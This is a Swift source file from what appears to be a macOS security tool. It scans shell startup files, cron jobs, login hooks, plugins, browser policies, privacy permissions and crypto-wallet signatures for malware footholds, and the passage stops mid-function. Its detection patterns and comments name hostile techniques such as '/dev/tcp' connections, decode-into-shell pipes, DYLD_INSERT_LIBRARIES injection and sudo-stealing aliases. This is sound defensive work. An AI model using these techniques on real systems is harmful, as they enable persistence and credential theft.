import Foundation
import AppKit
import Security
import SQLite3

/// Where malware gets a foothold beyond launchd: the other places that start code, the privacy permissions apps hold,
/// and wallet apps that may have been swapped. Read here; the helper alerts on changes as they happen.
enum Footholds {
    enum Kind: String, CaseIterable {
        case launchd = "Launch agents and daemons"
        case loginItems = "Login items"
        case background = "Background items"
        case reopened = "Apps reopened at login"
        case shell = "Shell startup files"
        case scheduled = "Scheduled tasks"
        case periodic = "Periodic scripts"
        case hooks = "Login and logout hooks"
        case loginPlugins = "Login screen plugins"
        case directory = "Directory services plugins"
        case spotlight = "Spotlight importers"
        case quickLook = "Quick Look plugins"
        case policies = "Browser and managed policies"
        case git = "Git settings"
        case ai = "AI tool commands"
        case access = "Logins, sudo and passwords"
        case network = "Where your traffic goes"

        var detail: String {
            switch self {
            case .launchd: "Programs macOS starts at login or at startup. Malware nearly always installs one to survive a restart."
            case .loginItems: "Apps that open when you log in, as System Settings lists them under General, Login Items."
            case .background: "Helpers that apps run in the background, also under Login Items."
            case .reopened: "Apps macOS opens again when you log back in."
            case .shell: "Files your terminal runs every time it opens. A download or a hidden program here runs every time too."
            case .scheduled: "cron and at jobs: commands that run on a timer, even when you're not using the Mac."
            case .periodic: "Scripts macOS runs as root every day, week or month."
            case .hooks: "Scripts that run as root whenever someone logs in or out. Nothing on a current Mac needs one."
            case .loginPlugins: "Plugins that run as root at the login screen and when you unlock. Work and school sign-in tools use them."
            case .directory: "Plugins that run inside macOS's account service, as root."
            case .spotlight: "Importers that run on every file Spotlight indexes."
            case .quickLook: "Plugins that run whenever you preview a file."
            case .policies: "Settings that can force browser extensions, a home page or a proxy on you. Work and school Macs have some."
            case .git: "Git settings that run a program whenever you use Git: hooks, helpers, pagers and aliases."
            case .ai: "MCP servers and hooks your AI tools start every time they open, or as they work."
            case .access: "Keys that can log in over SSH, sudo's rules, and the modules that check passwords."
            case .network: "The hosts file, proxies, DNS servers and certificates trusted for everyone: they decide where your traffic goes."
            }
        }
    }

    // MARK: Shell startup lines

    /// Lines in a shell startup file that do what malware does there: download, decode, drive AppleScript, open a raw
    /// connection, or run something hidden or from a shared folder. An alias counts only if it stands in for sudo or points at a
    /// hidden program; a function body only if the file calls it, zsh runs it as a hook, or it stands in for sudo.
    /// Keep in step with `riskyLines` in deadfalld, which alerts when one is added.
    nonisolated static func riskyLines(_ text: String) -> [(line: String, why: String)] {
        func has(_ s: String, _ pattern: String) -> Bool { s.range(of: pattern, options: .regularExpression) != nil }
        /// Each command's words, past exec, nohup and the like, without quotes or brackets.
        func commands(_ s: String) -> [[String]] {
            s.components(separatedBy: CharacterSet(charactersIn: ";|&")).map { seg in
                var words = seg.split(separator: " ").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: "\"'(){}")) }
                while let w = words.first, ["exec", "nohup", "command", "builtin", "nocorrect", "if", "then", "else", "do", "!", "time"].contains(w) || w.isEmpty {
                    words.removeFirst()
                }
                return words
            }
        }
        func pathlike(_ w: String) -> Bool { ["/", "~", "$HOME", "${HOME}"].contains(where: w.hasPrefix) }
        /// A program whose own name is hidden.
        func hidden(_ w: String) -> Bool {
            let name = (w as NSString).lastPathComponent
            return pathlike(w) && name.hasPrefix(".") && name != "." && name != ".."
        }
        /// In /tmp or /Users/Shared, or in a hidden folder other than your home's own dot folders such as ~/.local.
        func tucked(_ w: String) -> Bool {
            guard pathlike(w) else { return false }
            if has(w, #"^((/private)?/tmp/|/Users/Shared/)"#) { return true }
            var folders = w.split(separator: "/").dropLast()
            if w.hasPrefix("/Users/") { folders = folders.dropFirst(3) } else if !w.hasPrefix("/") { folders = folders.dropFirst(2) }
            return folders.contains { $0.hasPrefix(".") && $0 != "." && $0 != ".." }
        }
        /// In your Library folder, where apps keep their own files and nothing you start by hand lives.
        func library(_ w: String) -> Bool { has(w, #"^(~|\$HOME|\$\{HOME\}|/Users/[^/]+)/Library/"#) }
        let assignment = try! Regex(#"(?:^|[\s;&|(])([A-Z_][A-Z0-9_]*)="#)
        /// A variable the line sets, or launchctl sets for every app, that makes programs load code: always for those nobody
        /// sets by hand, and for the rest when what it names is tucked away. A project folder on PYTHONPATH is fine.
        func loads(_ line: String, _ cmds: [[String]]) -> String? {
            let set = line.matches(of: assignment).map { (String($0.output[1].substring ?? ""), String(line[$0.range.upperBound...])) }
                + cmds.filter { $0.count > 2 && $0[0].hasSuffix("launchctl") && $0[1] == "setenv" }.map { ($0[2], $0.dropFirst(3).joined(separator: " ")) }
            for (name, value) in set {
                let words = value.split(whereSeparator: { " \t:=\"'".contains($0) }).map(String.init)
                if name == "DYLD_INSERT_LIBRARIES" || name.hasPrefix("GIT_CONFIG") { return name }
                if ["BASH_ENV", "ENV"].contains(name) && words.first.map(pathlike) == true { return name }
                if name == "NODE_OPTIONS" && has(value, #"(^|[\s"'=])(-r|--require|--import|--loader|--experimental-loader)\b"#) { return name }
                if ["NODE_OPTIONS", "PYTHONPATH", "PYTHONSTARTUP", "GIT_SSH", "GIT_SSH_COMMAND"].contains(name) || name.hasPrefix("DYLD_"),
                   words.contains(where: { tucked($0) || library($0) }) { return name }
            }
            return nil
        }
        func why(_ line: String) -> String? {
            if line == tooBig { return "can't be checked" }
            let cmd = #"(^|[^\w.$-])"#      // the command itself, bare or with its folder, not the end of a longer name
            if has(line, cmd + #"(curl|wget|nscurl)\s"#) || line.contains("urlopen(") { return "downloads something" }
            let interpreters: Set = ["sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "fish", "python", "python3", "perl", "ruby", "node", "php", "osascript"]
            func runner(_ w: String?) -> Bool { w.map { interpreters.contains(($0 as NSString).lastPathComponent) } == true }
            // xxd -r and openssl -d only when what they decode goes into a shell (XCSSET's echo HEX | xxd -p -r | sh), not into a file
            let piped = line.split(separator: "|").map { $0.split(separator: " ").map(String.init) }
            let decodesIntoRunner = zip(piped, piped.dropFirst()).contains { seg, next in
                (seg.contains { $0.hasSuffix("xxd") } && seg.contains { $0.hasPrefix("-") && $0.contains("r") }
                    || seg.contains { $0.hasSuffix("openssl") } && seg.contains("-d"))
                    && runner(next.first { !$0.isEmpty })
            }
            if has(line, #"base64\s+(-d|-D|--decode)\b|b64decode"#) || decodesIntoRunner { return "decodes hidden text" }
            if has(line, cmd + #"osascript\s"#) { return "runs AppleScript" }
            if line.contains("/dev/tcp/") || line.contains("/dev/udp/") { return "opens a network connection" }
            if has(line, #"(^|[\s;])(export\s+)?ZDOTDIR="#) { return "moves where zsh looks for its startup files" }
            let cmds = commands(line)
            // The command itself, past sudo (the s1ngularity npm worm's sudo shutdown -h 0): not ssh host sudo reboot, nor compdef _reboot reboot
            if cmds.contains(where: { c in ["shutdown", "halt", "reboot"].contains(((c.drop { $0 == "sudo" || $0.hasPrefix("-") }.first ?? "") as NSString).lastPathComponent) }) {
                return "shuts the Mac down"
            }
            if cmds.contains(where: { $0.first.map(hidden) == true }) { return "runs a hidden program" }
            if cmds.contains(where: { $0.count > 1 && runner($0[0]) && hidden($0[1]) }) { return "runs a hidden script" }
            if cmds.contains(where: { ["source", "."].contains($0.first ?? "") && $0.count > 1 && tucked($0[1]) }) { return "runs a file from a hidden or shared folder" }
            let background = endsInBackground(line) || has(line, #"\bnohup\s|\bdisown\b|\bsetsid\s"#)
            if background && cmds.contains(where: { $0.first.map(tucked) == true }) { return "starts something in the background from a hidden or shared folder" }
            if background && cmds.contains(where: { $0.first.map(library) == true }) { return "starts something in the background from your Library folder" }
            if let name = loads(line, cmds) { return "sets \(name), which makes other programs load code from somewhere else" }
            return nil
        }
        /// Ends in & (zsh's &| and &! too), maybe inside a ): a program left running. Read from the end, never with a pattern
        /// that tries every run of spaces, which a line padded with thousands of them would make take hours.
        func endsInBackground(_ line: String) -> Bool {
            var end = Substring(line)
            while let c = end.last, c.isWhitespace || c == ")" { end.removeLast() }
            return (end.hasSuffix("&") && !end.hasSuffix("&&")) || end.hasSuffix("&|") || end.hasSuffix("&!")
        }
        /// Braces outside quotes, from `depth`: the depth after the line, and what follows a body that closed on it.
        func body(_ s: String, _ depth: Int) -> (Int, String) {
            var d = depth, quote: Character?
            for i in s.indices {
                let c = s[i]
                if let q = quote { if c == q { quote = nil } }
                else if c == "'" || c == "\"" { quote = c }
                else if c == "{" { d += 1 }
                else if c == "}" { d -= 1; if d == 0 { return (0, String(s[s.index(after: i)...])) } }
            }
            return (max(0, d), "")
        }
        let alias = try! Regex(#"^alias\s+(-\w+\s+)*([\w:.+-]+)=('[^']*'|"[^"]*"|[^\s;&|]*)(.*)$"#)
        let sudo = "stands in for sudo, which can catch your password"
        let header = #"^(function\s+[\w:.-]+(\s*\(\s*\))?|[\w:.-]+\s*\(\s*\))\s*"#
        // A body runs when its function is called, by the file or by zsh itself as a hook: only then does what's in it count.
        let hooks: Set<String> = ["precmd", "preexec", "chpwd", "periodic", "zshaddhistory", "zshexit", "command_not_found_handler", "command_not_found_handle"]
        var out: [(String, String)] = [], depth = 0, fn = ""
        var bodies: [String: [(String, String)]] = [:], calls: [String: Set<String>] = [:], called: Set<String> = []
        for raw in text.split(whereSeparator: \.isNewline) {
            let whole = raw.trimmingCharacters(in: .whitespaces)
            if whole.isEmpty || whole.hasPrefix("#") { continue }
            // A line too long to check quickly is a finding of its own, like a file too big to read: no pattern runs over it, so
            // none can be made to crawl. Its braces still count, so a function it closes stays closed.
            if whole.utf8.count > 8 << 10 || whole.hasSuffix(longLine) {
                out.append((whole.hasSuffix(longLine) ? whole : String(String.UnicodeScalarView(whole.unicodeScalars.prefix(80))) + longLine, "can't be checked"))
                if depth > 0 || has(whole, header) { depth = body(whole, depth).0 }
                continue
            }
            var line = whole, found: String?, inside: String?
            if depth > 0 || has(whole, header) {
                var code = whole
                if depth == 0, let r = whole.range(of: header, options: .regularExpression) {
                    // The name alone: what's left of "function name ()" or "name()" before a space or the parenthesis.
                    fn = String(String(whole[r]).replacingOccurrences(of: #"^function\s+"#, with: "", options: .regularExpression).prefix { $0 != "(" && !$0.isWhitespace })
                    if has(whole, #"^(function\s+sudo\b|sudo\s*\(\s*\))"#) { found = sudo }
                    code = String(whole[r.upperBound...])
                }
                code = String(code.drop { " \t;&|{}".contains($0) })
                inside = why(code)
                for c in commands(code) { if let f = c.first { calls[fn, default: []].insert(f) } }
                (depth, line) = body(whole, depth)
            } else if whole.hasPrefix("alias ") {
                guard let m = whole.wholeMatch(of: alias) else { continue }
                let program = commands(String(m.output[3].substring ?? "").trimmingCharacters(in: CharacterSet(charactersIn: "'\""))).first?.first ?? ""
                if m.output[2].substring == "sudo" && !["sudo", "/usr/bin/sudo"].contains(program) { found = sudo }
                else if hidden(program) || tucked(program) { found = "points a command at a hidden program or a shared folder" }
                line = String(m.output[4].substring ?? "")
            }
            line = String(line.drop { " \t;&|".contains($0) })
            if found == nil && !line.isEmpty { found = why(line) }
            for c in commands(line) {
                if let f = c.first { called.insert(f) }
                if c.first == "add-zsh-hook", c.count > 2 { called.insert(c[2]) }
            }
            if let r = line.range(of: #"PROMPT_COMMAND=["']?[\w:.-]+"#, options: .regularExpression) {
                called.insert(line[r].replacingOccurrences(of: #"^PROMPT_COMMAND=["']?"#, with: "", options: .regularExpression))
            }
            if let found { out.append((whole, found)) } else if let inside { bodies[fn, default: []].append((whole, inside)) }
        }
        // What runs: the functions called or hooked, and the ones those call.
        var reached = called.union(hooks).union(bodies.keys.filter { $0.hasPrefix("TRAP") }), queue = Array(reached)
        while let n = queue.popLast() { for c in calls[n] ?? [] where reached.insert(c).inserted { queue.append(c) } }
        for (name, lines) in bodies.sorted(by: { $0.key < $1.key }) where reached.contains(name) { out += lines }
        return out
    }

    // MARK: Startup places beyond launchd

    /// Every startup file zsh and bash read. Keep in step with `Engine.shellFiles` in deadfalld.
    nonisolated static let shellFiles = [".zshenv", ".zprofile", ".zshrc", ".zlogin", ".zlogout", ".profile", ".bash_profile", ".bash_login", ".bashrc"]
    nonisolated static let systemShellFiles = ["zshenv", "zprofile", "zshrc", "zlogin", "zlogout", "zshrc_Apple_Terminal", "profile", "bashrc", "bashrc_Apple_Terminal"]

    /// Stands for the middle of a startup file too big to read whole, which can't be checked. Keep in step with deadfalld's.
    nonisolated static let tooBig = "[the middle of this file: it's over 512 KB, more than Deadfall reads]"
    /// Ends the start of a line too long to check, which stands for it. Keep in step with deadfalld's.
    nonisolated static let longLine = " … [the rest of this line: it's over 8 KB, more than Deadfall checks]"

    /// A startup file's text: a regular file only, at most 256 KB from each end with `tooBig` between, bytes that aren't UTF-8 replaced rather than
    /// refused (zsh runs a file with one). Doesn't wait on a pipe. Keep in step with `readStartupFile` in deadfalld.
    nonisolated static func read(_ path: String) -> String? {
        let fd = Darwin.open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC)
        guard fd >= 0 else { return nil }
        defer { close(fd) }
        var st = stat()
        guard fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG else { return nil }
        let edge = 256 * 1024, size = Int(st.st_size)
        func text(at offset: Int, _ count: Int) -> String {
            var buf = [UInt8](repeating: 0, count: count)
            let got = pread(fd, &buf, count, off_t(offset))
            return String(decoding: buf.prefix(max(0, got)), as: UTF8.self)
        }
        return size <= 2 * edge ? text(at: 0, size) : text(at: 0, edge) + "\n" + tooBig + "\n" + text(at: size - edge, edge)
    }

    /// Every startup place but launchd's folders, which `Audits.listStartupItems` reads, and a note when some couldn't be read.
    nonisolated static func startup(home: URL = Paths.home) -> (items: [StartupItem], note: String?) {
        let fm = FileManager.default, h = home.path
        let root = (try? Data(contentsOf: Paths.systemSupport.appending(path: "startup.json")))
            .flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] }
        var out: [StartupItem] = []
        func file(_ path: String, _ kind: Kind, scope: String, extra: [String] = []) {
            guard let text = read(path) else { return }
            out.append(StartupItem(label: path.hasPrefix(h + "/") ? "~" + path.dropFirst(h.count) : path, plist: path, program: path, scope: scope,
                                   signature: nil, concerns: extra + riskyLines(text).map { "A line \($0.why): \($0.line)" }, kind: kind))
        }

        out += btmItems(root?["btm"] as? String ?? "", uid: Int(getuid()))

        // Apps reopened at login
        let byHost = home.appending(path: "Library/Preferences/ByHost")
        for f in (try? fm.contentsOfDirectory(atPath: byHost.path)) ?? [] where f.hasPrefix("com.apple.loginwindow.") {
            let apps = NSDictionary(contentsOf: byHost.appending(path: f))?["TALAppsToRelaunchAtLogin"] as? [[String: Any]] ?? []
            for a in apps {
                guard let path = a["Path"] as? String else { continue }
                let (sig, concerns) = programConcerns(path)
                out.append(StartupItem(label: appName(path + "/"), plist: "reopen|" + path, program: path, scope: "You", signature: sig, concerns: concerns, kind: .reopened))
            }
        }

        // Shell startup files
        for f in shellFiles { file(h + "/" + f, .shell, scope: "You") }
        for f in systemShellFiles { file("/etc/" + f, .shell, scope: "All users") }

        // cron and at: yours from crontab, everyone else's and at jobs from the helper
        func cron(_ text: String, scope: String, at path: String) {
            for line in text.split(whereSeparator: \.isNewline).map({ $0.trimmingCharacters(in: .whitespaces) })
            where !line.isEmpty && !line.hasPrefix("#") && line.range(of: #"^\w+\s*="#, options: .regularExpression) == nil {
                out.append(StartupItem(label: line, plist: path + "|" + line, program: path, scope: scope, signature: nil,
                                       concerns: riskyLines(line).map { "It \($0.why)" }, kind: .scheduled))
            }
        }
        cron(sh("/usr/bin/crontab", ["-l"]).out, scope: "You", at: "/usr/lib/cron/tabs/" + NSUserName())
        for (user, text) in (root?["cron"] as? [String: String] ?? [:]) where user != NSUserName() {
            cron(text, scope: user == "root" ? "As root" : "As \(user)", at: "/usr/lib/cron/tabs/" + user)
        }
        for (job, text) in (root?["at"] as? [String: String] ?? [:]) {
            let command = text.split(whereSeparator: \.isNewline).last.map(String.init) ?? job
            out.append(StartupItem(label: command, plist: "/usr/lib/cron/jobs/" + job, program: "/usr/lib/cron/jobs/" + job, scope: "Runs once",
                                   signature: nil, concerns: riskyLines(command).map { "It \($0.why)" }, kind: .scheduled))
        }

        // Periodic scripts
        for dir in ["daily", "weekly", "monthly"] {
            for f in (try? fm.contentsOfDirectory(atPath: "/etc/periodic/" + dir)) ?? [] { file("/etc/periodic/\(dir)/\(f)", .periodic, scope: "As root") }
            file("/etc/\(dir).local", .periodic, scope: "As root")
        }
        for f in ["/etc/periodic.conf", "/etc/periodic.conf.local"] { file(f, .periodic, scope: "As root") }

        // Login and logout hooks: root's from the helper, and the shared preferences anyone can read
        var hooks = root?["hooks"] as? [String: String] ?? [:]
        let shared = NSDictionary(contentsOfFile: "/Library/Preferences/com.apple.loginwindow.plist") as? [String: Any] ?? [:]
        for k in ["LoginHook", "LogoutHook"] { if let v = shared[k] as? String { hooks[k] = v } }
        for (k, script) in hooks.sorted(by: { $0.key < $1.key }) {
            let (sig, concerns) = programConcerns(script)
            let lines = read(script).map { riskyLines($0).map { "A line \($0.why): \($0.line)" } } ?? []
            out.append(StartupItem(label: k == "LoginHook" ? "Login hook" : "Logout hook", plist: "hook|" + k, program: script, scope: "As root",
                                   signature: sig, concerns: ["Runs as root every time someone logs \(k == "LoginHook" ? "in" : "out")"] + concerns + lines, kind: .hooks))
        }

        // Plugins: anything in these folders is code that macOS loads for you
        let plugins: [(String, Kind)] = [("/Library/Security/SecurityAgentPlugins", .loginPlugins), ("/Library/DirectoryServices/PlugIns", .directory),
                                         ("/Library/Spotlight", .spotlight), (h + "/Library/Spotlight", .spotlight),
                                         ("/Library/QuickLook", .quickLook), (h + "/Library/QuickLook", .quickLook)]
        for (dir, kind) in plugins {
            for f in (try? fm.contentsOfDirectory(atPath: dir)) ?? [] where !f.hasPrefix(".") && f != "ExtensionsCache" {
                let path = dir + "/" + f
                let (sig, concerns) = programConcerns(path)
                out.append(StartupItem(label: f, plist: path, program: path, scope: dir.hasPrefix(h) ? "You" : "All users", signature: sig, concerns: concerns, kind: kind))
            }
        }

        // Browser and managed policies
        let managed = "/Library/Managed Preferences"
        let tops = ((try? fm.contentsOfDirectory(atPath: managed)) ?? []).map { managed + "/" + $0 }
        let policyFiles = tops + tops.filter { !$0.hasSuffix(".plist") }.flatMap { d in ((try? fm.contentsOfDirectory(atPath: d)) ?? []).map { d + "/" + $0 } }
            + ["com.google.Chrome", "com.microsoft.Edge", "com.brave.Browser"].map { "/Library/Preferences/\($0).plist" }
        for path in policyFiles where path.hasSuffix(".plist") && !path.hasSuffix("/complete.plist") {
            guard let d = NSDictionary(contentsOfFile: path) as? [String: Any] else { continue }
            out.append(StartupItem(label: (path as NSString).lastPathComponent, plist: path, program: path, scope: path.hasPrefix(managed) ? "Managed" : "All users",
                                   signature: nil, concerns: forced(d), kind: .policies))
        }

        // Git, AI tool, access and network settings, as the helper read them
        let kinds: [String: Kind] = ["git": .git, "ai": .ai, "access": .access, "network": .network]
        for s in root?["settings"] as? [[String: String]] ?? [] {
            guard let path = s["path"], let text = s["text"], let kind = kinds[s["spot"] ?? ""] else { continue }
            let serious = ["high", "critical"].contains(s["severity"] ?? "")
            out.append(StartupItem(label: text, plist: path + "|" + text, program: path, scope: path.hasPrefix(h + "/") ? "You" : "All users",
                                   signature: nil, concerns: serious ? ["It " + (s["what"] ?? "")] : [], kind: kind))
        }

        let note = root == nil ? "Login items, background items, other users' scheduled tasks, root's login hooks, and the Git, AI tool, login and network settings need Deadfall's helper, which has the administrator rights to read them. Turn on protection to see them." : nil
        return (out, note)
    }

    /// Login and background items, from the helper's copy of sfltool dumpbtm: yours and the system's.
    nonisolated static func btmItems(_ text: String, uid: Int) -> [StartupItem] {
        btmRecords(text).compactMap { r in
            let type = r.fields["Type"] ?? ""
            guard [uid, 0, -2].contains(r.uid), !type.hasPrefix("legacy") else { return nil }     // legacy jobs are read from launchd's folders
            let kind: Kind
            if type.hasPrefix("app") || type.hasPrefix("login item") { kind = .loginItems }
            else if type.hasPrefix("agent") || type.hasPrefix("daemon") { kind = .background }
            else { return nil }
            let program = r.fields["Executable Path"] ?? (r.fields["URL"]).flatMap { URL(string: $0) }?.path ?? ""
            var (sig, concerns) = programConcerns(program)
            // macOS keeps an item after its app is deleted. With its program gone it can't run: a leftover, not a worry.
            let gone = concerns == ["Program is missing"]
            if gone { concerns = [] }
            let notes = [r.fields["Disposition"]?.contains("disabled") == true ? "turned off" : nil, gone ? "left over, its program is gone" : nil].compactMap { $0 }
            return StartupItem(label: (r.fields["Name"] ?? (program as NSString).lastPathComponent) + (notes.isEmpty ? "" : " (\(notes.joined(separator: ", ")))"),
                               plist: (r.fields["Identifier"] ?? program) + "|\(r.uid)", program: program,
                               scope: r.uid == uid ? "You" : "System", signature: sig, concerns: concerns, kind: kind)
        }
    }

    /// The signature of a startup program and what's odd about where it lives.
    nonisolated static func programConcerns(_ program: String) -> (Signature?, [String]) {
        guard program.hasPrefix("/") else { return (nil, []) }       // sfltool gives some helpers relative to their app
        guard FileManager.default.fileExists(atPath: program) else { return (nil, ["Program is missing"]) }
        var c: [String] = []
        if ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: program.hasPrefix) { c.append("Runs from a shared folder") }
        if program.contains("/.") { c.append("Program is hidden") }
        // Its signature can't be read from here, which isn't the same as it having none.
        guard access(program, R_OK) == 0 else { return (nil, c + ["Only root can read it"]) }
        let sig = signature(of: URL(fileURLWithPath: program))
        if !sig.trusted { c.append(sig.label) }
        return (sig, c)
    }

    /// Browser policies that take choices away from you, in plain words.
    nonisolated static func forced(_ d: [String: Any]) -> [String] {
        [(["ExtensionInstallForcelist", "ExtensionSettings"], "Installs browser extensions you can't remove"),
         (["ExtensionInstallSources"], "Lets extensions install from outside the store"),
         (["HomepageLocation", "RestoreOnStartupURLs", "NewTabPageLocation"], "Sets your home page"),
         (["DefaultSearchProviderSearchURL"], "Sets your search engine"),
         (["ProxyServer", "ProxyPacUrl", "ProxyMode", "ProxySettings"], "Routes your browsing through a proxy")]
            .filter { keys, _ in keys.contains { d[$0] != nil } }.map(\.1)
    }

    /// `sfltool dumpbtm`'s records: each item's fields, under the user they belong to.
    nonisolated static func btmRecords(_ text: String) -> [(uid: Int, fields: [String: String])] {
        var out: [(Int, [String: String])] = [], uid = Int.min, item: [String: String]?
        func flush() { if let i = item, !i.isEmpty { out.append((uid, i)) }; item = nil }
        for raw in text.split(whereSeparator: \.isNewline) {
            let line = raw.trimmingCharacters(in: .whitespaces)
            if line.hasPrefix("Records for UID ") {
                flush()
                uid = Int(line.dropFirst(16).prefix { $0 == "-" || $0.isNumber }) ?? Int.min
            } else if line.hasPrefix("#"), line.hasSuffix(":"), Int(line.dropFirst().dropLast()) != nil {
                flush(); item = [:]
            } else if item != nil, let r = line.range(of: ": ") {
                item?[String(line[..<r.lowerBound])] = String(line[r.upperBound...])
            }
        }
        flush()
        return out
    }

    // MARK: Permissions

    struct Grant: Identifiable {
        var id: String { client }
        let client: String              // bundle ID or path, as macOS records it
        let name: String
        let path: String?               // nil: not on this Mac any more
        let powers: [String]
        let anchor: String              // where System Settings lists the first of them
        let signature: Signature?
        var impostor = false            // the app found isn't the code macOS gave the permission to
        var flag: String? {
            if impostor { return "The \(name) on this Mac isn't the copy macOS gave this to. Another program with its name has it." }
            guard path != nil else { return nil }      // a removed app's leftover can't use it
            guard let signature, signature.trusted else { return "\(signature?.label ?? "Unsigned"). Nobody verifiable made it." }
            return nil
        }
    }

    nonisolated static let powers: [(service: String, label: String, anchor: String)] = [
        ("kTCCServiceSystemPolicyAllFiles", "Full Disk Access", "Privacy_AllFiles"), ("kTCCServiceAccessibility", "Accessibility", "Privacy_Accessibility"),
        ("kTCCServiceScreenCapture", "Screen Recording", "Privacy_ScreenCapture"), ("kTCCServiceListenEvent", "Input Monitoring", "Privacy_ListenEvent"),
        ("kTCCServiceCamera", "Camera", "Privacy_Camera"), ("kTCCServiceMicrophone", "Microphone", "Privacy_Microphone"),
        ("kTCCServiceAppleEvents", "Automation", "Privacy_Automation"), ("kTCCServiceDeveloperTool", "Developer Tools", "Privacy_DevTools"),
    ]

    /// Allowed powerful permissions in one TCC.db, read-only, with the code requirement macOS recorded. Empty when there's no
    /// file: macOS makes yours only once an app asks for something. nil when macOS won't let Deadfall read it: that takes Full Disk Access.
    nonisolated static func tccRows(_ path: String) -> [(service: String, client: String, byPath: Bool, csreq: Data?)]? {
        let fd = open(path, O_RDONLY)
        guard fd >= 0 else { return errno == ENOENT ? [] : nil }
        close(fd)
        let uri = "file:" + (path.addingPercentEncoding(withAllowedCharacters: .urlPathAllowed) ?? path)
        let services = powers.map { "'\($0.service)'" }.joined(separator: ",")
        let sql = "SELECT service, client, client_type, csreq FROM access WHERE auth_value IN (2,3) AND service IN (\(services))"
        // macOS keeps it open for writing; a read-only reader that can't share its lock reads the file as it stands
        for suffix in ["?mode=ro", "?immutable=1"] {
            var db: OpaquePointer?, st: OpaquePointer?
            defer { sqlite3_finalize(st); sqlite3_close(db) }
            guard sqlite3_open_v2(uri + suffix, &db, SQLITE_OPEN_READONLY | SQLITE_OPEN_URI, nil) == SQLITE_OK,
                  sqlite3_prepare_v2(db, sql, -1, &st, nil) == SQLITE_OK, let st else { continue }
            var rows: [(String, String, Bool, Data?)] = []
            var rc = sqlite3_step(st)
            while rc == SQLITE_ROW {
                let req = sqlite3_column_blob(st, 3).map { Data(bytes: $0, count: Int(sqlite3_column_bytes(st, 3))) }
                rows.append((String(cString: sqlite3_column_text(st, 0)), String(cString: sqlite3_column_text(st, 1)), sqlite3_column_int(st, 2) == 1, req))
                rc = sqlite3_step(st)
            }
            if rc == SQLITE_DONE { return rows }
        }
        return nil
    }

    /// Who holds which powerful permission, one row per app, the odd ones first. `blocked`: a database Deadfall couldn't read.
    nonisolated static func grants(dbs: [String] = ["/Library/Application Support/com.apple.TCC/TCC.db",
                                                    Paths.home.path + "/Library/Application Support/com.apple.TCC/TCC.db"]) -> (grants: [Grant], blocked: Bool) {
        var blocked = false, by: [String: (byPath: Bool, services: Set<String>, csreq: Data?)] = [:]
        for db in dbs {
            guard let rows = tccRows(db) else { blocked = true; continue }
            for r in rows {
                by[r.client, default: (r.byPath, [], nil)].services.insert(r.service)
                if let c = r.csreq { by[r.client]?.csreq = c }
            }
        }
        let out = by.map { client, v -> Grant in
            let path = v.byPath ? (FileManager.default.fileExists(atPath: client) ? client : nil)
                                : NSWorkspace.shared.urlForApplication(withBundleIdentifier: client)?.path
            let held = powers.filter { v.services.contains($0.service) }
            return Grant(client: client, name: path.map { appName($0.hasSuffix(".app") ? $0 + "/" : $0) } ?? client, path: path,
                         powers: held.map(\.label), anchor: held.first?.anchor ?? "Privacy",
                         signature: path.map { signature(of: URL(fileURLWithPath: $0)) },
                         impostor: path != nil && v.csreq.map { satisfies(path!, $0) } == false)
        }
        return (out.sorted { ($0.flag == nil ? 1 : 0, $0.name.lowercased()) < ($1.flag == nil ? 1 : 0, $1.name.lowercased()) }, blocked)
    }

    /// Whether the code at `path` is what a recorded code requirement names. Keep in step with `satisfies` in deadfalld.
    nonisolated static func satisfies(_ path: String, _ requirement: Data) -> Bool {
        var code: SecStaticCode?, req: SecRequirement?
        guard SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code,
              SecRequirementCreateWithData(requirement as CFData, [], &req) == errSecSuccess else { return false }
        return SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSDoNotValidateResources), req) == errSecSuccess
    }

    // MARK: Wallet apps

    /// Wallet apps by name and the bundle names they install as. Keep in step with `Engine.wallets` in deadfalld.
    nonisolated static let wallets: [(name: String, bundles: [String])] = [
        ("Ledger Live", ["Ledger Live.app", "Ledger Wallet.app"]), ("Exodus", ["Exodus.app"]), ("Trezor Suite", ["Trezor Suite.app"]),
        ("Atomic Wallet", ["Atomic Wallet.app"]), ("Electrum", ["Electrum.app"]), ("Sparrow", ["Sparrow.app"]), ("Wasabi Wallet", ["Wasabi Wallet.app"]),
        ("Bitcoin Core", ["Bitcoin-Qt.app", "Bitcoin Core.app"]), ("Guarda", ["Guarda.app"]), ("Coinomi", ["Coinomi.app", "Coinomi Wallet.app"]),
    ]
    /// Each vendor's Apple developer team, only where it could be verified.
    // Limit: empty. No wallet was installed on the Mac this was built on, and no vendor publishes its team ID, so none
    // could be checked. Add one only from a genuine, notarized copy (codesign -dv shows TeamIdentifier) or the vendor's own
    // documentation. Until then every wallet is held to the team it was first seen with.
    nonisolated static let vendorTeams: [String: String] = [:]

    struct WalletCheck: Identifiable {
        var id: String { path }
        let name, path: String
        let level: Analysis.Level
        let headline, detail: String
    }

    /// Whether this copy is the real wallet. `broken` is why the deep signature check failed, nil when every file matches.
    /// `pin` is the team to remember, the first time an unknown vendor's wallet is seen.
    nonisolated static func judge(_ name: String, signer: Analysis.Signer, team: String?, broken: String?, vendor: String?, pinned: String?)
        -> (level: Analysis.Level, headline: String, detail: String, pin: String?) {
        let fake = "This isn't the real \(name). Don't open it or type your recovery phrase."
        let fresh = " Delete it and download \(name) again from its official site."
        if let broken { return (.bad, fake, "Its files don't match its developer's signature (\(broken)). Someone changed it after it was signed." + fresh, nil) }
        switch signer {
        case .unsigned, .adhoc, .selfSigned, .broken, .development:
            return (.bad, "Nobody verifiable signed this copy of \(name). Don't type your recovery phrase into it.", "It's \(signer.label.lowercased())." + fresh, nil)
        default: break
        }
        let t = team ?? "none"
        if let vendor {
            return team == vendor ? (.good, "\(name) checks out.", "Signed by its developer (team \(t)) and unchanged since.", nil)
                                  : (.bad, fake, "It's signed by team \(t), not by \(name)'s developer (team \(vendor))." + fresh, nil)
        }
        if let pinned, pinned != t {
            return (.bad, fake, "It's signed by team \(t), but it was team \(pinned) when Deadfall first saw it. Genuine updates almost never change that." + fresh, nil)
        }
        guard signer == .developerID(notarized: true) || signer == .appStore else {
